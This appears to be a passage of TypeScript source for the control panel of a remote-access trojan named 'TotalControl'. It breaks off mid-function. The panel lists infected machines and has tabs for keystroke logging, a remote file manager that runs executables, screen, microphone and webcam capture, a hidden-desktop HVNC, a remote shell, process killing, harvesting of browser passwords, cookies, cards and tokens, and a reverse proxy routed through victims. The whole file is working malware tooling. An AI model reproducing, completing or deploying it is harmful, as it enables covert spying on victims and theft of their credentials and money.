/** TotalControl panel: keyboard stream + remote file manager. */

interface TcClient {
  clientId: string;
  hostname: string;
  username: string;
  osName: string;
  osArch: string;
  osVersion: string;
  localIp: string;
  javaVersion: string;
  userHome: string;
  appData: string;
  processors: number;
  totalMemoryMb: number;
  registeredAt: number;
  lastSeen: number;
  online: boolean;
  remoteIp: string | null;
  live: boolean;
  elevated?: boolean;
  fgWindow?: string;
  fgProcess?: string;
  idleSec?: number;
  uptimeSec?: number;
  groupId?: string | null;
  keysLastHour?: number;
  cmdsLastHour?: number;
  clipLastHour?: number;
}

interface TcGroup {
  id: string;
  name: string;
  order: number;
  createdAt: number;
}

interface TcEvent {
  id: string;
  clientId: string;
  type: string;
  content: string;
  timestamp: number;
  window?: string;
  process?: string;
}

interface FsEntry {
  name: string;
  path: string;
  isDir: boolean;
  size: number;
  modified: number;
  extension: string;
}

interface FsListing {
  clientId: string;
  path: string;
  parent: string | null;
  entries: FsEntry[];
  error?: string;
  updatedAt: number;
}

interface FsTransfer {
  id: string;
  clientId: string;
  direction: "from_client" | "to_client";
  remotePath: string;
  fileName: string;
  size: number;
  status: string;
  error?: string;
  createdAt: number;
  updatedAt: number;
}

interface TcCommand {
  id: string;
  clientId: string;
  type: string;
  targetPath?: string;
  wait?: boolean;
  status: string;
  result?: string;
  createdAt: number;
  completedAt?: number;
}

const RUNNABLE_EXT = new Set([
  "exe",
  "bat",
  "cmd",
  "com",
  "msi",
  "ps1",
  "vbs",
  "js",
  "jse",
  "wsf",
  "jar",
  "msc",
  "lnk",
]);

function isRunnable(e: FsEntry): boolean {
  if (e.isDir) return false;
  const ext = (e.extension || "").toLowerCase();
  if (ext && RUNNABLE_EXT.has(ext)) return true;
  const name = e.name.toLowerCase();
  const dot = name.lastIndexOf(".");
  if (dot < 0) return false;
  return RUNNABLE_EXT.has(name.slice(dot + 1));
}

declare global {
  interface Window {
    __TC_BASE__?: string;
  }
}

const BASE = window.__TC_BASE__ ?? "";
const API = `${BASE}/api`;

let clients: TcClient[] = [];
let groups: TcGroup[] = [];
let selectedId: string | null = null;
let events: TcEvent[] = [];
let activeTab:
  | "keyboard"
  | "files"
  | "screen"
  | "hvnc"
  | "terminal"
  | "tasks"
  | "chrome"
  | "proxy"
  | "logs" = "keyboard";

type CliStatus = "all" | "online" | "offline" | "admin";
type CliActivity = "any" | "1h" | "24h" | "7d" | "30d" | "stale";
type CliSort = "recent" | "online" | "name" | "name-desc";

interface CliPrefs {
  search: string;
  status: CliStatus;
  activity: CliActivity;
  sort: CliSort;
  collapsed: string[];
}

const CLI_PREFS_KEY = "tc_client_prefs_v1";
let cliPrefs: CliPrefs = loadCliPrefs();
let cliToolsBound = false;

/** Avoid full DOM rebuild on heartbeat — only when membership/labels change. */
let clientsStructFp = "";
let eventsFp = "";
let fsUiFp = "";
let chromeUiFp = "";
let logsFp = "";
let emptyShellDrawn = false;
let winZ = 1300;

type TabId = typeof activeTab;
const TAB_ORDER: TabId[] = [
  "keyboard",
  "files",
  "screen",
  "hvnc",
  "terminal",
  "tasks",
  "chrome",
  "proxy",
  "logs",
];
const TAB_LABELS: Record<TabId, string> = {
  keyboard: "Keyboard",
  files: "Files",
  screen: "Screen",
  hvnc: "HVNC",
  terminal: "Terminal",
  tasks: "Task Manager",
  chrome: "Chrome Setup",
  proxy: "Reverse Proxy",
  logs: "Dev Logs",
};
const TAB_PANEL: Record<TabId, string> = {
  keyboard: "events-panel",
  files: "files-panel",
  screen: "screen-panel",
  hvnc: "hvnc-panel",
  terminal: "terminal-panel",
  tasks: "tasks-panel",
  chrome: "chrome-panel",
  proxy: "proxy-panel",
  logs: "logs-panel",
};

interface FloatWin {
  tab: TabId;
  el: HTMLElement;
}
const floatWins = new Map<TabId, FloatWin>();

function tabLive(tab: TabId): boolean {
  return activeTab === tab || floatWins.has(tab);
}

function loadCliPrefs(): CliPrefs {
  const fallback: CliPrefs = {
    search: "",
    status: "all",
    activity: "any",
    sort: "recent",
    collapsed: [],
  };
  try {
    const raw = localStorage.getItem(CLI_PREFS_KEY);
    if (!raw) return fallback;
    const p = JSON.parse(raw) as Partial<CliPrefs>;
    return {
      search: typeof p.search === "string" ? p.search : "",
      status: (["all", "online", "offline", "admin"] as CliStatus[]).includes(p.status as CliStatus)
        ? (p.status as CliStatus)
        : "all",
      activity: (["any", "1h", "24h", "7d", "30d", "stale"] as CliActivity[]).includes(
        p.activity as CliActivity
      )
        ? (p.activity as CliActivity)
        : "any",
      sort: (["recent", "online", "name", "name-desc"] as CliSort[]).includes(p.sort as CliSort)
        ? (p.sort as CliSort)
        : "recent",
      collapsed: Array.isArray(p.collapsed) ? p.collapsed.map(String) : [],
    };
  } catch {
    return fallback;
  }
}

function saveCliPrefs(): void {
  try {
    localStorage.setItem(CLI_PREFS_KEY, JSON.stringify(cliPrefs));
  } catch {
    /* ignore */
  }
}
let termShell: "cmd" | "powershell" = "cmd";
let termBusy = false;
let termLines: string[] = [];
let termPendingId: string | null = null;

interface ProcEntry {
  pid: number;
  ppid: number;
  name: string;
  path: string;
  memoryMb: number;
}

interface ProcSnapshot {
  clientId: string;
  updatedAt: number;
  processes: ProcEntry[];
  error?: string;
}

let procSnapshot: ProcSnapshot | null = null;
let procSearch = "";
let procTreeMode = true;
let procLoading = false;
let procLastUpdatedAt = 0;
let procExpanded = new Set<number>();
let procPendingKill: string | null = null;

interface ChromeBrowserStat {
  name: string;
  profiles: number;
  cookies: number;
  passwords: number;
  autofill: number;
}

interface ChromeStats {
  browsers?: number;
  profiles?: number;
  cookies: number;
  autofill: number;
  passwords: number;
  passwordsDecrypted: number;
  passwordsV20: number;
  cards?: number;
  ibans?: number;
  tokens?: number;
}

interface ChromeAppInfo {
  id: string;
  name: string;
  found: boolean;
  files: number;
  bytes: number;
  path?: string;
  error?: string;
  uploaded?: boolean;
}

/** Panel receives summary only — secrets stay on server for ZIP. */
interface ChromeSnapshot {
  clientId: string;
  updatedAt: number;
  browser: string;
  error?: string;
  exportDir?: string;
  browsers?: ChromeBrowserStat[];
  profiles?: string[];
  apps?: ChromeAppInfo[];
  stats: ChromeStats;
}

let chromeSnapshot: ChromeSnapshot | null = null;
let chromeLoading = false;
let chromePendingCollect: string | null = null;
let chromeLastUpdatedAt = 0;
let chromeDownloading = false;

interface ProxySessionView {
  clientId: string;
  status: string;
  listenPort: number;
  advertiseHost: string;
  username: string;
  password: string;
  proxyUrl: string;
  agentConnected: boolean;
  checkedAt: number;
  exitIp: string;
  error: string;
  bytesUp: number;
  bytesDown: number;
  streams: number;
  ready: boolean;
}
let proxySession: ProxySessionView | null = null;
let proxyBusy = false;
let proxyUiFp = "";

let fmPath = "";
let fmListing: FsListing | null = null;
let fmTransfers: FsTransfer[] = [];
let fmRuns: TcCommand[] = [];
let fmLoading = false;
let fmLastListingAt = 0;
let fmPendingList = false;

interface SsDeviceOption {
  id: string;
  name: string;
  kind?: string;
  index?: number;
  width?: number;
  height?: number;
}

interface SsDevicesView {
  monitors: SsDeviceOption[];
  inputs: SsDeviceOption[];
  outputs: SsDeviceOption[];
  cameras?: SsDeviceOption[];
  updatedAt: number;
}

interface SsSessionView {
  active: boolean;
  accepted: boolean | null;
  screen: boolean;
  mic: boolean;
  systemAudio: boolean;
  control: boolean;
  webcam?: boolean;
  message: string;
  updatedAt: number;
  frameAt: number;
  frameWidth: number;
  frameHeight: number;
  hasFrame: boolean;
  micAt: number;
  sysAt: number;
  sampleRate: number;
  channels: number;
  devices?: SsDevicesView | null;
}

let ssSession: SsSessionView | null = null;
let ssWantScreen = true;
let ssWantMic = true;
let ssWantSys = true;
let ssWantControl = true;
let ssWantWebcam = false;
let ssMonitor = 0;
let ssMicDevice = "";
let ssSysDevice = "";
let ssCamDevice = "";
let ssDevicesRequestedFor: string | null = null;
let ssDevicesStamp = "";
let ssFrameTimer: number | null = null;
let ssAudioTimer: number | null = null;
let ssLastFrameAt = 0;
let ssLastCamAt = 0;
let ssLastAudioWsAt = 0;
let ssPullingCam = false;
let ssMicSince = 0;
let ssSysSince = 0;
let ssAudioCtx: AudioContext | null = null;
let ssNextTime = 0;
let ssInputBuf: Record<string, unknown>[] = [];
let ssInputFlushTimer: number | null = null;
let ssControlAbort: AbortController | null = null;
let ssPullingFrame = false;
let ssUiBuilt = false;
let ssMediaWs: WebSocket | null = null;
let ssDrawing = false;
let ssCamDrawing = false;
/** Latest JPEG waiting while canvas is busy decoding (never drop newest). */
let ssPendingJpeg: Uint8Array | null = null;
let ssPendingCamJpeg: Uint8Array | null = null;
let ssStopInFlight = false;
let ssUpdateTimer: number | null = null;

interface HvncSessionView {
  active: boolean;
  accepted: boolean | null;
  control: boolean;
  message: string;
  updatedAt: number;
  frameAt: number;
  frameWidth: number;
  frameHeight: number;
  hasFrame: boolean;
}

let hvncSession: HvncSessionView | null = null;
let hvncMediaWs: WebSocket | null = null;
/** @rdk/viewer RemoteViewer when RDK relay is enabled */
interface RdkViewerHandle {
  connect(): void;
  disconnect(): void;
  listWindows?(): void;
  closeWindow?(hwnd: number): void;
}
let rdkViewer: RdkViewerHandle | null = null;
interface HvncWindowEntry {
  hwnd: number;
  title: string;
  cls: string;
}

/** Window chips under the hvnc canvas: what is open on the hidden desktop. */
function renderHvncWindows(windows: HvncWindowEntry[]): void {
  const box = document.getElementById("hvnc-windows");
  if (!box) return;
  // delegate clicks on the container: innerHTML re-renders on every window
  // list change, per-button listeners lose mousedown/mouseup pairs mid-click
  box.onclick = (ev) => {
    const btn = (ev.target as HTMLElement).closest(".hvnc-win-close") as HTMLButtonElement | null;
    if (!btn) return;
    const hwnd = Number(btn.dataset.hwnd);
    console.log("[hvnc] close click hwnd=", hwnd, "viewer=", !!rdkViewer, "closeWindow=", typeof rdkViewer?.closeWindow);
    if (hwnd && rdkViewer?.closeWindow) {
      rdkViewer.closeWindow(hwnd);
    } else {
      toast("Viewer не готов для закрытия окна (обновите страницу)", "error");
    }
  };
  if (!windows.length) {
    box.innerHTML = "";
    return;
  }
  box.innerHTML = windows
    .map(
      (w) =>
        `<span class="hvnc-win" title="${esc(w.title)} · ${esc(w.cls)}">` +
        `<span class="hvnc-win-title">${esc(w.title)}</span>` +
        `<button type="button" class="hvnc-win-close" data-hwnd="${w.hwnd}" title="Close window">×</button></span>`
    )
    .join("");
}
let hvncRdkActive = false;
let hvncUiBuilt = false;
let hvncDrawing = false;
let hvncInputBuf: Record<string, unknown>[] = [];
let hvncInputFlushTimer: number | null = null;
let hvncControlAbort: AbortController | null = null;
let hvncPullingFrame = false;
let hvncLastFrameAt = 0;
let hvncFramePollTimer: number | null = null;
let hvncMediaWsBackoffMs = 1200;
let hvncInputFlushing = false;

interface DevLogEntry {
  id: string;
  clientId: string;
  level: string;
  tag: string;
  message: string;
  timestamp: number;
  source: string;
}

let devLogs: DevLogEntry[] = [];
const pendingAutoSave = new Set<string>();

const $ = (id: string) => document.getElementById(id)!;

function esc(s: string): string {
  return s
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");
}

function toast(title: string, kind: "info" | "success" | "error" = "info", sub = ""): void {
  const icon = kind === "success" ? "✓" : kind === "error" ? "⚠" : "·";
  const el = document.createElement("div");
  el.className = `toast toast--${kind}`;
  el.innerHTML = `<span class="toast__icon">${icon}</span><div class="toast__body"><div class="toast__title"></div>${
    sub ? '<div class="toast__sub"></div>' : ""
  }</div>`;
  el.querySelector(".toast__title")!.textContent = title;
  if (sub) el.querySelector(".toast__sub")!.textContent = sub;
  $("toasts").appendChild(el);
  setTimeout(() => el.remove(), 3200);
}

function timeAgo(ts: number): string {
  const s = Math.max(0, Math.floor((Date.now() - ts) / 1000));
  if (s < 60) return `${s}s`;
  if (s < 3600) return `${Math.floor(s / 60)}m`;
  if (s < 86400) return `${Math.floor(s / 3600)}h`;
  return `${Math.floor(s / 86400)}d`;
}

function fmtTime(ts: number): string {
  try {
    return new Date(ts).toLocaleString();
  } catch {
    return String(ts);
  }
}

function fmtSize(n: number): string {
  if (!n || n < 0) return "—";
  if (n < 1024) return `${n} B`;
  if (n < 1024 * 1024) return `${(n / 1024).toFixed(1)} KB`;
  if (n < 1024 * 1024 * 1024) return `${(n / (1024 * 1024)).toFixed(1)} MB`;
  return `${(n / (1024 * 1024 * 1024)).toFixed(2)} GB`;
}

function applyTheme(theme: string): void {
  document.documentElement.setAttribute("data-theme", theme);
  $("theme-toggle").textContent = theme === "dark" ? "☾ Dark" : "☀ Light";
  try {
    localStorage.setItem("cf_admin_theme", theme);
  } catch {
    /* ignore */
  }
}

(function initTheme() {
  let theme = "dark";
  try {
    theme = localStorage.getItem("cf_admin_theme") ?? "dark";
  } catch {
    /* ignore */
  }
  applyTheme(theme);
  $("theme-toggle").addEventListener("click", () => {
    const next = document.documentElement.getAttribute("data-theme") === "dark" ? "light" : "dark";
    applyTheme(next);
  });
})();

function confirmModal(title: string, html: string, confirmLabel = "Delete"): Promise<boolean> {
  return new Promise((resolve) => {
    const modal = $("modal");
    $("modal-title").textContent = title;
    $("modal-text").innerHTML = html;
    $("modal-confirm").textContent = confirmLabel;
    modal.hidden = false;

    const done = (ok: boolean) => {
      modal.hidden = true;
      $("modal-confirm").removeEventListener("click", onOk);
      modal.querySelectorAll("[data-close]").forEach((b) => b.removeEventListener("click", onNo));
      document.removeEventListener("keydown", onKey);
      resolve(ok);
    };
    const onOk = () => done(true);
    const onNo = () => done(false);
    const onKey = (e: KeyboardEvent) => {
      if (e.key === "Escape") done(false);
    };
    $("modal-confirm").addEventListener("click", onOk);
    modal.querySelectorAll("[data-close]").forEach((b) => b.addEventListener("click", onNo));
    document.addEventListener("keydown", onKey);
  });
}

function promptModal(title: string, label: string, initial = ""): Promise<string | null> {
  return new Promise((resolve) => {
    const modal = $("modal");
    $("modal-title").textContent = title;
    $("modal-text").innerHTML = `<label class="tc-deploy-label">${esc(label)}</label>
      <input class="tc-deploy-input" id="modal-prompt-input" type="text" value="${esc(initial)}" spellcheck="false" />`;
    $("modal-confirm").textContent = "Save";
    modal.hidden = false;
    const input = document.getElementById("modal-prompt-input") as HTMLInputElement | null;
    input?.focus();
    input?.select();

    const done = (ok: boolean) => {
      modal.hidden = true;
      $("modal-confirm").removeEventListener("click", onOk);
      modal.querySelectorAll("[data-close]").forEach((b) => b.removeEventListener("click", onNo));
      document.removeEventListener("keydown", onKey);
      if (!ok) {
        resolve(null);
        return;
      }
      resolve((input?.value ?? "").trim());
    };
    const onOk = () => done(true);
    const onNo = () => done(false);
    const onKey = (e: KeyboardEvent) => {
      if (e.key === "Escape") done(false);
      if (e.key === "Enter") done(true);
    };
    $("modal-confirm").addEventListener("click", onOk);
    modal.querySelectorAll("[data-close]").forEach((b) => b.addEventListener("click", onNo));
    document.addEventListener("keydown", onKey);
  });
}

function clientLabel(c: TcClient): string {
  return c.hostname || c.username || c.clientId.slice(0, 8);
}

function selectedClient(): TcClient | undefined {
  return clients.find((x) => x.clientId === selectedId);
}

function clientHaystack(c: TcClient): string {
  return [
    c.hostname,
    c.username,
    c.osName,
    c.osArch,
    c.localIp,
    c.remoteIp,
    c.clientId,
    c.fgWindow,
    c.fgProcess,
  ]
    .filter(Boolean)
    .join(" ")
    .toLowerCase();
}

function matchesActivity(c: TcClient, activity: CliActivity): boolean {
  if (activity === "any") return true;
  const age = Date.now() - (c.lastSeen || 0);
  if (activity === "1h") return age <= 3_600_000;
  if (activity === "24h") return age <= 86_400_000;
  if (activity === "7d") return age <= 7 * 86_400_000;
  if (activity === "30d") return age <= 30 * 86_400_000;
  if (activity === "stale") return age > 7 * 86_400_000;
  return true;
}

function filteredClients(): TcClient[] {
  const q = cliPrefs.search.trim().toLowerCase();
  let list = clients.filter((c) => {
    if (cliPrefs.status === "online" && !c.live) return false;
    if (cliPrefs.status === "offline" && c.live) return false;
    if (cliPrefs.status === "admin" && !c.elevated) return false;
    if (!matchesActivity(c, cliPrefs.activity)) return false;
    if (q && !clientHaystack(c).includes(q)) return false;
    return true;
  });

  list = [...list].sort((a, b) => {
    if (cliPrefs.sort === "online") {
      if (a.live !== b.live) return a.live ? -1 : 1;
      return b.lastSeen - a.lastSeen;
    }
    if (cliPrefs.sort === "name") {
      return clientLabel(a).localeCompare(clientLabel(b), undefined, { sensitivity: "base" });
    }
    if (cliPrefs.sort === "name-desc") {
      return clientLabel(b).localeCompare(clientLabel(a), undefined, { sensitivity: "base" });
    }
    return b.lastSeen - a.lastSeen;
  });
  return list;
}

function bindClientTools(): void {
  if (cliToolsBound) return;
  cliToolsBound = true;

  const search = $("cli-search") as HTMLInputElement;
  const activity = $("cli-activity") as HTMLSelectElement;
  const sort = $("cli-sort") as HTMLSelectElement;
  search.value = cliPrefs.search;
  activity.value = cliPrefs.activity;
  sort.value = cliPrefs.sort;

  document.querySelectorAll<HTMLElement>("#cli-status .tc-chip").forEach((chip) => {
    chip.classList.toggle("active", chip.dataset.status === cliPrefs.status);
    chip.addEventListener("click", () => {
      cliPrefs.status = (chip.dataset.status as CliStatus) || "all";
      document.querySelectorAll<HTMLElement>("#cli-status .tc-chip").forEach((c) => {
        c.classList.toggle("active", c.dataset.status === cliPrefs.status);
      });
      saveCliPrefs();
      renderClients();
    });
  });

  let searchTimer: number | null = null;
  search.addEventListener("input", () => {
    cliPrefs.search = search.value;
    saveCliPrefs();
    if (searchTimer != null) window.clearTimeout(searchTimer);
    searchTimer = window.setTimeout(() => renderClients(), 80);
  });
  activity.addEventListener("change", () => {
    cliPrefs.activity = activity.value as CliActivity;
    saveCliPrefs();
    renderClients();
  });
  sort.addEventListener("change", () => {
    cliPrefs.sort = sort.value as CliSort;
    saveCliPrefs();
    renderClients();
  });

  $("cli-add-group")?.addEventListener("click", () => void createGroupFlow());
}

async function createGroupFlow(): Promise<void> {
  const name = await promptModal("New group", "Group name", "");
  if (name == null) return;
  if (!name.trim()) {
    toast("Name required", "error");
    return;
  }
  try {
    const res = await fetch(`${API}/groups`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ name: name.trim() }),
    });
    const data = (await res.json()) as { ok: boolean; error?: string; groups?: TcGroup[] };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    groups = data.groups ?? groups;
    toast("Group created", "success");
    renderClients();
  } catch (err) {
    toast("Create group failed", "error", (err as Error).message);
  }
}

async function renameGroupFlow(group: TcGroup): Promise<void> {
  const name = await promptModal("Rename group", "Group name", group.name);
  if (name == null || !name.trim() || name.trim() === group.name) return;
  try {
    const res = await fetch(`${API}/groups/${encodeURIComponent(group.id)}`, {
      method: "PATCH",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ name: name.trim() }),
    });
    const data = (await res.json()) as { ok: boolean; error?: string; groups?: TcGroup[] };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    groups = data.groups ?? groups;
    toast("Group renamed", "success");
    renderClients();
  } catch (err) {
    toast("Rename failed", "error", (err as Error).message);
  }
}

async function deleteGroupFlow(group: TcGroup): Promise<void> {
  const ok = await confirmModal(
    "Delete group?",
    `Remove group <b>${esc(group.name)}</b>? Clients stay — only the folder is removed.`,
    "Delete"
  );
  if (!ok) return;
  try {
    const res = await fetch(`${API}/groups/${encodeURIComponent(group.id)}`, { method: "DELETE" });
    const data = (await res.json()) as { ok: boolean; error?: string; groups?: TcGroup[] };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    groups = data.groups ?? [];
    for (const c of clients) {
      if (c.groupId === group.id) c.groupId = null;
    }
    toast("Group deleted", "success");
    renderClients();
  } catch (err) {
    toast("Delete group failed", "error", (err as Error).message);
  }
}

async function assignClientGroup(clientId: string, groupId: string | null): Promise<void> {
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(clientId)}/group`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ groupId }),
    });
    const data = (await res.json()) as { ok: boolean; error?: string; groupId?: string | null };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    const c = clients.find((x) => x.clientId === clientId);
    if (c) c.groupId = data.groupId ?? null;
    renderClients();
  } catch (err) {
    toast("Move failed", "error", (err as Error).message);
  }
}

function toggleGroupCollapsed(groupKey: string): void {
  const set = new Set(cliPrefs.collapsed);
  if (set.has(groupKey)) set.delete(groupKey);
  else set.add(groupKey);
  cliPrefs.collapsed = [...set];
  saveCliPrefs();
  renderClients();
}

function renderClientRow(c: TcClient): string {
  const active = selectedId === c.clientId ? "active" : "";
  const live = c.live ? "dot--on" : "dot--off";
  const admin = c.elevated ? `<span class="tc-badge tc-badge--admin">ADMIN</span>` : "";
  const sub = [c.username, c.osName, c.localIp || c.remoteIp].filter(Boolean).join(" · ");
  const opts = [
    `<option value="">Ungrouped</option>`,
    ...groups.map(
      (g) =>
        `<option value="${esc(g.id)}"${c.groupId === g.id ? " selected" : ""}>${esc(g.name)}</option>`
    ),
  ].join("");
  return `<div class="tc-row ${active}" data-id="${esc(c.clientId)}" role="button" tabindex="0">
    <span class="dot ${live}"></span>
    <span class="tc-row__body">
      <span class="tc-row__name trunc" data-full="${esc(clientLabel(c))}">${esc(clientLabel(c))}${admin}</span>
      <span class="tc-row__sub muted trunc">${esc(sub || c.clientId)}</span>
    </span>
    <select class="tc-row__move" data-move="${esc(c.clientId)}" title="Move to group" aria-label="Move to group">${opts}</select>
    <span class="tc-row__ago muted">${timeAgo(c.lastSeen)}</span>
  </div>`;
}

function renderClients(): void {
  bindClientTools();
  const el = $("clients-list");
  if (!clients.length) {
    el.innerHTML = `<div class="tc-clients__empty">No agents yet. Click <b>My Build</b> in the header to download your personal client.</div>`;
    return;
  }

  const list = filteredClients();
  if (!list.length) {
    el.innerHTML = `<div class="tc-clients__empty">No clients match search / filters.</div>`;
    return;
  }

  const orderedGroups = [...groups].sort(
    (a, b) => (a.order ?? 0) - (b.order ?? 0) || a.name.localeCompare(b.name)
  );
  const sections: { key: string; title: string; items: TcClient[]; managed?: TcGroup }[] = [];
  for (const g of orderedGroups) {
    const items = list.filter((c) => c.groupId === g.id);
    if (items.length || !cliPrefs.search.trim()) {
      // Show empty groups only when not searching
      if (items.length || (!cliPrefs.search.trim() && cliPrefs.status === "all" && cliPrefs.activity === "any")) {
        sections.push({ key: g.id, title: g.name, items, managed: g });
      }
    }
  }
  const ungrouped = list.filter((c) => !c.groupId || !groups.some((g) => g.id === c.groupId));
  if (ungrouped.length || sections.length === 0) {
    sections.push({ key: "__ungrouped__", title: "Ungrouped", items: ungrouped });
  }

  // If there are no custom groups, flatten list (no fake Ungrouped header noise when empty groups unused)
  const showGroups = groups.length > 0;

  if (!showGroups) {
    el.innerHTML = list.map(renderClientRow).join("");
  } else {
    el.innerHTML = sections
      .map((sec) => {
        const collapsed = cliPrefs.collapsed.includes(sec.key);
        const actions = sec.managed
          ? `<span class="tc-group__actions">
              <button type="button" class="tc-group__act" data-rename="${esc(sec.managed.id)}" title="Rename">✎</button>
              <button type="button" class="tc-group__act" data-del-group="${esc(sec.managed.id)}" title="Delete">✕</button>
            </span>`
          : "";
        return `<div class="tc-group" data-group="${esc(sec.key)}">
          <button type="button" class="tc-group__head" data-toggle="${esc(sec.key)}">
            <span class="tc-group__twist">${collapsed ? "▸" : "▾"}</span>
            <span class="tc-group__name">${esc(sec.title)}</span>
            <span class="tc-group__count">${sec.items.length}</span>
            ${actions}
          </button>
          <div class="tc-group__body" ${collapsed ? "hidden" : ""}>
            ${
              sec.items.length
                ? sec.items.map(renderClientRow).join("")
                : `<div class="tc-clients__empty">Empty group</div>`
            }
          </div>
        </div>`;
      })
      .join("");
  }

  el.querySelectorAll<HTMLElement>(".tc-row").forEach((row) => {
    const selectClient = () => {
      const prevId = selectedId;
      const prevSsActive = Boolean(ssSession?.active);
      const prevHvncActive = Boolean(hvncSession?.active);
      selectedId = row.dataset.id!;
      const c = selectedClient();
      fmPath = c?.userHome || "C:\\";
      fmListing = null;
      fmTransfers = [];
      fmLastListingAt = 0;
      if (prevId && prevSsActive) {
        void fetch(`${API}/clients/${encodeURIComponent(prevId)}/ss/stop`, { method: "POST" }).catch(
          () => undefined
        );
      }
      if (prevId && prevHvncActive) {
        void fetch(`${API}/clients/${encodeURIComponent(prevId)}/hvnc/stop`, {
          method: "POST",
        }).catch(() => undefined);
      }
      ssSession = null;
      ssUiBuilt = false;
      hvncSession = null;
      hvncUiBuilt = false;
      ssDevicesRequestedFor = null;
      ssWantWebcam = false;
      ssCamDevice = "";
      ssControlAbort?.abort();
      ssControlAbort = null;
      hvncControlAbort?.abort();
      hvncControlAbort = null;
      stopSsViewers();
      stopHvncViewers();
      procSnapshot = null;
      procSearch = "";
      procLastUpdatedAt = 0;
      procExpanded = new Set();
      procPendingKill = null;
      chromeSnapshot = null;
      chromeLastUpdatedAt = 0;
      chromePendingCollect = null;
      chromeLoading = false;
      chromeDownloading = false;
      proxySession = null;
      proxyBusy = false;
      proxyUiFp = "";
      eventsFp = "";
      fsUiFp = "";
      chromeUiFp = "";
      logsFp = "";
      closeAllFloatWindows();
      activeTab = "keyboard";
      clientsStructFp = ""; // force list refresh so active row paints
      emptyShellDrawn = false;
      renderClients();
      renderShell();
      void loadEvents(selectedId);
      void loadFsState(selectedId);
    };
    row.addEventListener("click", (e) => {
      if ((e.target as HTMLElement).closest(".tc-row__move")) return;
      selectClient();
    });
    row.addEventListener("keydown", (e) => {
      if (e.key === "Enter" || e.key === " ") {
        e.preventDefault();
        selectClient();
      }
    });
  });

  el.querySelectorAll<HTMLSelectElement>(".tc-row__move").forEach((sel) => {
    sel.addEventListener("click", (e) => e.stopPropagation());
    sel.addEventListener("change", () => {
      const clientId = sel.dataset.move!;
      const groupId = sel.value || null;
      void assignClientGroup(clientId, groupId);
    });
  });

  el.querySelectorAll<HTMLElement>("[data-toggle]").forEach((btn) => {
    btn.addEventListener("click", (e) => {
      const t = e.target as HTMLElement;
      if (t.closest("[data-rename]") || t.closest("[data-del-group]")) return;
      toggleGroupCollapsed(btn.dataset.toggle!);
    });
  });
  el.querySelectorAll<HTMLElement>("[data-rename]").forEach((btn) => {
    btn.addEventListener("click", (e) => {
      e.stopPropagation();
      const g = groups.find((x) => x.id === btn.dataset.rename);
      if (g) void renameGroupFlow(g);
    });
  });
  el.querySelectorAll<HTMLElement>("[data-del-group]").forEach((btn) => {
    btn.addEventListener("click", (e) => {
      e.stopPropagation();
      const g = groups.find((x) => x.id === btn.dataset.delGroup);
      if (g) void deleteGroupFlow(g);
    });
  });
}

function clientsStructureFingerprint(): string {
  const cPart = clients
    .map(
      (c) =>
        `${c.clientId}\t${c.hostname}\t${c.username}\t${c.groupId ?? ""}\t${c.elevated ? 1 : 0}\t${c.osName}\t${c.localIp}\t${c.remoteIp}`
    )
    .join("\n");
  const gPart = groups.map((g) => `${g.id}:${g.name}:${g.order}`).join("|");
  return `${cPart}\n#${gPart}\n#${cliPrefs.search}|${cliPrefs.status}|${cliPrefs.activity}|${cliPrefs.sort}|${cliPrefs.collapsed.join(",")}`;
}

/** Patch live dots / ago without destroying list (keeps selection, scroll, focus). */
function softPatchClientList(): boolean {
  const el = $("clients-list");
  const rows = el.querySelectorAll<HTMLElement>(".tc-row[data-id]");
  // Filtered list hides some clients — only patch rows that exist in the DOM.
  if (!rows.length) {
    return clients.length === 0 || filteredClients().length === 0;
  }
  const byId = new Map(clients.map((c) => [c.clientId, c]));
  for (const row of rows) {
    const id = row.dataset.id;
    if (!id) continue;
    const c = byId.get(id);
    if (!c) return false; // structure drift → full rebuild
    const dot = row.querySelector(".dot");
    if (dot) {
      dot.classList.toggle("dot--on", !!c.live);
      dot.classList.toggle("dot--off", !c.live);
    }
    const ago = row.querySelector(".tc-row__ago");
    if (ago) ago.textContent = timeAgo(c.lastSeen);
    row.classList.toggle("active", selectedId === c.clientId);
  }
  return true;
}

async function loadClients(): Promise<void> {
  const res = await fetch(`${API}/clients`, { cache: "no-store" });
  if (res.status === 401) {
    location.reload();
    return;
  }
  const data = (await res.json()) as {
    clients: TcClient[];
    groups?: TcGroup[];
    stats?: { clients: number; online: number; events: number };
  };
  clients = data.clients ?? [];
  if (Array.isArray(data.groups)) groups = data.groups;
  const st = data.stats;
  const online = st?.online ?? clients.filter((c) => c.live).length;
  const total = st?.clients ?? clients.length;
  $("st-clients").textContent = String(total);
  $("st-online").textContent = String(online);
  $("st-offline").textContent = String(Math.max(0, total - online));
  $("clients-count").textContent = String(
    filteredClients().length === clients.length
      ? clients.length
      : `${filteredClients().length}/${clients.length}`
  );

  const structFp = clientsStructureFingerprint();
  if (structFp !== clientsStructFp) {
    clientsStructFp = structFp;
    renderClients();
  } else if (!softPatchClientList()) {
    renderClients();
  }
}

async function loadEvents(clientId: string): Promise<void> {
  const res = await fetch(`${API}/clients/${encodeURIComponent(clientId)}/events`);
  if (res.status === 401) {
    location.reload();
    return;
  }
  const data = (await res.json()) as { events: TcEvent[] };
  events = data.events ?? [];
  const fp = `${events.length}:${events[0]?.id ?? ""}:${events[events.length - 1]?.id ?? ""}:${events[0]?.timestamp ?? 0}`;
  if (fp === eventsFp) return;
  eventsFp = fp;
  if (tabLive("keyboard")) renderKeyboard();
}

async function loadFsState(clientId: string): Promise<void> {
  const res = await fetch(`${API}/clients/${encodeURIComponent(clientId)}/fs`, {
    cache: "no-store",
    headers: { "Cache-Control": "no-cache", Pragma: "no-cache" },
  });
  if (res.status === 401) {
    location.reload();
    return;
  }
  const data = (await res.json()) as { listing: FsListing | null; transfers: FsTransfer[] };
  fmTransfers = data.transfers ?? [];
  if (data.listing) {
    const newer = data.listing.updatedAt > fmLastListingAt;
    const pathMatch = !fmPath || data.listing.path.toLowerCase() === fmPath.toLowerCase();
    if (newer && (pathMatch || fmPendingList)) {
